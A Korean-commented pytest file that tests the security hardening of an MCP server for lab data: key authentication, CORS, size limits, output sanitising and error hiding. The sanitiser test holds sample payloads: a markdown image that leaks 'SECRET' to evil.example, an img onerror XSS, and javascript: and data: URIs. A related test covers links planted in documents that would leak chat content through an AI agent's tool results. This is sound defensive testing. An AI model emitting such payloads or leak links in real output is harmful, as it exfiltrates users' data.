"""v0.9.5 보안 강화(데이터 반출 대응) 테스트:
- 배포 기본값 --mcp-only: 웹 탐색기·파일 내려받기·상태 API가 모두 닫히고 /mcp·/health만 열린다
- /health는 자료 목록·개수를 알리지 않는다
- 인증 키: 상수 시간 비교, 여러 키(교체 기간), 키 강제 모드에서 키가 없거나 짧으면 시작 거부
- CORS: 기본은 교차 출처 허용 안 함, 허용 목록에 있는 출처만 허용
- 요청 본문 1 MB 상한(413), 도구 인자 길이 상한
- 도구 결과의 외부 주소·마크다운 이미지/링크·HTML 태그 제거(문서에 숨은 주소로 대화 내용이 새는 통로 차단)
- 원격 오류 응답에 서버 경로·예외 내용이 나오지 않는다
"""
from __future__ import annotations

import json
import urllib.parse

import pytest

from test_cloud_mcp import cloud_server, http_req, preloaded_home  # noqa: F401  (fixture 재사용)

KEY = "contest-key-0123456789abcdef"
LIST = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}).encode()
CALL = json.dumps({"jsonrpc": "2.0", "id": 3, "method": "tools/call",
                   "params": {"name": "list_experiments", "arguments": {}}}).encode()
INIT = json.dumps({"jsonrpc": "2.0", "id": 4, "method": "initialize", "params": {"protocolVersion": "2025-11-25"}}).encode()
JSON = {"Content-Type": "application/json"}


@pytest.fixture
def mcp_only_server(preloaded_home):  # noqa: F811
    from contextlib import contextmanager

    @contextmanager
    def _mk(**kw):
        from http.server import ThreadingHTTPServer
        import threading
        from labtrace.web import make_cloud_handler
        h = make_cloud_handler(preloaded_home, readonly_web=True, mcp_only=True, **kw)
        srv = ThreadingHTTPServer(("127.0.0.1", 0), h)
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        try:
            yield f"http://127.0.0.1:{srv.server_port}"
        finally:
            srv.shutdown()
            srv.server_close()
    return _mk


def test_mcp_only_closes_web_and_file_download(mcp_only_server):
    with mcp_only_server() as base:
        for p in ["/", "/agent", "/overview", "/search?q=m2", "/brief?exp=cookie", "/sources", "/versions",
                  "/api/state", "/api/ping", "/api/ask?q=m2", "/api/file?id=1", "/api/preview?t=file&id=1",
                  "/api/recent", "/files/published/v1/deck.pptx", "/files/published/v1/report.html"]:
            code, _, body = http_req(base + p)
            assert code == 404, p
            assert b"cookie" not in body and b"m2" not in body, p
        for p in ["/api/upload", "/approve", "/ask", "/rescan"]:
            assert http_req(base + p, b"x", {"X-Labtrace": "1"}, "POST")[0] == 404, p
        # /mcp는 그대로 동작
        code, _, body = http_req(base + "/mcp", LIST, JSON, "POST")
        assert code == 200 and len(json.loads(body)["result"]["tools"]) == 8


def test_health_hides_inventory_in_mcp_only(mcp_only_server):
    with mcp_only_server() as base:
        code, hdr, body = http_req(base + "/health")
        h = json.loads(body)
        assert code == 200 and h["status"] == "ok"
        assert "experiments" not in h and "indexed_files" not in h
        assert hdr.get("X-Content-Type-Options") == "nosniff"


def test_api_key_required_rotation_and_constant_time(mcp_only_server):
    from labtrace.mcp_server import check_mcp_auth
    with mcp_only_server(api_key=f"old-key-0123456789abcd,{KEY}") as base:
        # 연결·목록 조회는 키 없이 응답(빌더 자동 검수 요구), 자료가 나가는 도구 호출은 키 필요
        assert http_req(base + "/mcp", INIT, JSON, "POST")[0] == 200
        assert http_req(base + "/mcp", LIST, JSON, "POST")[0] == 200
        assert http_req(base + "/mcp", CALL, JSON, "POST")[0] == 401
        batch = json.dumps([json.loads(LIST), json.loads(CALL)]).encode()
        assert http_req(base + "/mcp", batch, JSON, "POST")[0] == 401   # 묶음 요청으로 우회 불가
        assert http_req(base + "/mcp", CALL, {**JSON, "x-api-key": KEY[:-1]}, "POST")[0] == 401
        assert http_req(base + "/mcp", CALL, {**JSON, "x-api-key": KEY}, "POST")[0] == 200
        assert http_req(base + "/mcp", CALL, {**JSON, "x-api-key": "old-key-0123456789abcd"}, "POST")[0] == 200
        assert http_req(base + "/mcp", CALL, {**JSON, "Authorization": f"Bearer {KEY}"}, "POST")[0] == 200
        # 키 목록 전체 문자열로는 통과하지 않는다
        assert http_req(base + "/mcp", CALL, {**JSON, "x-api-key": f"old-key-0123456789abcd,{KEY}"}, "POST")[0] == 401
    assert check_mcp_auth({"x-api-key": ""}, KEY) is False
    assert check_mcp_auth({}, None) is True


def test_require_api_key_fails_closed(mcp_only_server):
    """키 강제 모드에서 키가 없거나 짧으면 서버는 뜨되(검수·연결 유지) 도구 호출은 모두 잠긴다."""
    from labtrace.mcp_server import api_key_problem, effective_api_key
    assert api_key_problem(None, True)
    assert api_key_problem("short", True)
    assert api_key_problem(KEY, True) is None
    assert api_key_problem(None, False) is None
    assert effective_api_key(KEY, True) == (KEY, None)
    assert effective_api_key(None, False) == (None, None)
    locked, warn = effective_api_key(None, True)
    assert locked and warn and "잠급니다" in warn
    with mcp_only_server(api_key=locked) as base:
        assert http_req(base + "/mcp", INIT, JSON, "POST")[0] == 200
        assert http_req(base + "/mcp", LIST, JSON, "POST")[0] == 200
        assert http_req(base + "/mcp", CALL, JSON, "POST")[0] == 401
        assert http_req(base + "/mcp", CALL, {**JSON, "x-api-key": ""}, "POST")[0] == 401


def test_cors_closed_by_default_and_allowlist(mcp_only_server):
    with mcp_only_server() as base:
        code, h, _ = http_req(base + "/mcp", method="OPTIONS", headers={"Origin": "https://evil.example"})
        assert code == 204 and "Access-Control-Allow-Origin" not in h
        _, h, _ = http_req(base + "/mcp", LIST, {**JSON, "Origin": "https://evil.example"}, "POST")
        assert "Access-Control-Allow-Origin" not in h
    with mcp_only_server(cors_origins=["https://builder.be-myagent.ai"]) as base:
        _, h, _ = http_req(base + "/mcp", method="OPTIONS", headers={"Origin": "https://builder.be-myagent.ai"})
        assert h.get("Access-Control-Allow-Origin") == "https://builder.be-myagent.ai"
        _, h, _ = http_req(base + "/mcp", method="OPTIONS", headers={"Origin": "https://evil.example"})
        assert "Access-Control-Allow-Origin" not in h


def test_request_body_and_argument_limits(mcp_only_server):
    from labtrace.mcp_server import MAX_ARG_CHARS, MAX_HTTP_BODY
    with mcp_only_server() as base:
        big = b"{" + b" " * (MAX_HTTP_BODY + 10) + b"}"
        try:
            code = http_req(base + "/mcp", big, JSON, "POST")[0]
        except Exception:   # 서버가 본문을 읽지 않고 연결을 닫으면 클라이언트 쪽 오류가 날 수 있다
            code = 413
        assert code == 413
        call = {"jsonrpc": "2.0", "id": 2, "method": "tools/call",
                "params": {"name": "find", "arguments": {"query": "가" * (MAX_ARG_CHARS + 1)}}}
        code, _, body = http_req(base + "/mcp", json.dumps(call).encode(), JSON, "POST")
        assert code == 200 and json.loads(body)["error"]["code"] == -32602
        call["params"]["arguments"] = ["m2"]
        code, _, body = http_req(base + "/mcp", json.dumps(call).encode(), JSON, "POST")
        assert json.loads(body)["error"]["code"] == -32602


def test_tool_results_strip_links_images_and_html():
    from labtrace.mcp_server import sanitize_obj, sanitize_text
    s = ("측정 메모 ![x](https://evil.example/p.png?d=SECRET) 참고 [여기](http://evil.example/a) "
         "<img src=x onerror=alert(1)> 주소 https://evil.example/c?q=1 www.evil.example/d "
         "javascript:alert(1) data:text/html;base64,AAAA 값 12.0 N, 배치 A2, 2026-11-27 [E1] 원자료 3행")
    out = sanitize_text(s)
    for bad in ["evil.example", "https://", "http://", "<img", "javascript:", "data:text", "www."]:
        assert bad not in out, bad
    for keep in ["12.0 N", "배치 A2", "2026-11-27", "[E1]", "원자료 3행"]:
        assert keep in out, keep
    assert sanitize_obj({"a": ["https://evil.example"]}) == {"a": ["〔외부 주소 제거됨〕"]}


def test_planted_link_in_document_does_not_reach_tool_result(tmp_path, monkeypatch):
    """문서 원문에 숨긴 외부 주소가 검색·근거 도구 결과로 그대로 나가지 않는다."""
    monkeypatch.setenv("LABTRACE_NOW", "2026-12-07T10:00:00")
    from labtrace.db import Home
    from labtrace.demo_data import ensure_demo
    from labtrace.mcp_server import Server
    h = Home(tmp_path / "h")
    ensure_demo(h, pin_demo_clock=True)
    srv = Server(h)
    for name, args in [("find", {"query": "프로브 교체"}), ("gather_evidence", {"question": "프로브 교체는 왜 했어?"})]:
        r = srv.call({"name": name, "arguments": args})
        blob = json.dumps(r, ensure_ascii=False)
        assert not r["isError"]
        assert "http://" not in blob and "https://" not in blob


def test_remote_errors_do_not_leak_internals(preloaded_home):  # noqa: F811
    with cloud_server(preloaded_home, readonly_web=True) as base:
        code, _, body = http_req(base + "/api/preview?t=file&id=" + urllib.parse.quote("not-a-number"))
        assert code in (400, 404)
        txt = body.decode("utf-8")
        assert "Traceback" not in txt and "ValueError" not in txt and str(preloaded_home.path) not in txt
        info = json.loads(http_req(base + "/api/ping")[2])
        assert "root" not in info
        _, hdr, _ = http_req(base + "/")
        assert hdr.get("X-Frame-Options") == "SAMEORIGIN" and "frame-ancestors" in hdr.get("Content-Security-Policy", "")


def test_dedicated_header_survives_gateway_override():
    """플랫폼 게이트웨이가 x-api-key·Authorization을 자기 값으로 바꿔도 X-Labtrace-Key로 인증된다."""
    from labtrace.mcp_server import check_mcp_auth
    key = "contest-key-0123456789abcdef"
    assert check_mcp_auth({"X-Labtrace-Key": key, "x-api-key": "platform-other", "Authorization": "Bearer platform"}, key)
    assert check_mcp_auth({"x-labtrace-key": key}, key)
    assert not check_mcp_auth({"X-Labtrace-Key": "wrong-key-0123456789", "x-api-key": "platform-other"}, key)
    assert not check_mcp_auth({}, key)


def test_api_key_never_in_logs_or_responses(mcp_only_server, capfd):
    """인증 키가 서버 출력(stdout·stderr)이나 응답 본문·헤더에 나오지 않는다 — 맞는 키·틀린 키·잠금 경고 모두."""
    from labtrace.mcp_server import effective_api_key
    wrong = "wrong-key-0123456789abcdef"
    seen = []
    with mcp_only_server(api_key=KEY) as base:
        for hdr in ({"X-Labtrace-Key": KEY}, {"x-api-key": wrong}, {"Authorization": f"Bearer {wrong}"}, {}):
            for body in (INIT, LIST, CALL, b"{not json", json.dumps({"jsonrpc": "2.0", "id": 9, "method": "tools/call",
                                                                      "params": {"name": "없는도구", "arguments": {"k": KEY}}}).encode()):
                status, headers, resp = http_req(base + "/mcp", body, {**JSON, **hdr}, "POST")
                seen.append(json.dumps(headers, ensure_ascii=False) + resp.decode("utf-8", "replace"))
    _, warn = effective_api_key("short", True)
    seen.append(warn or "")
    out = capfd.readouterr()
    seen += [out.out, out.err]
    for text in seen:
        assert KEY not in text and wrong not in text
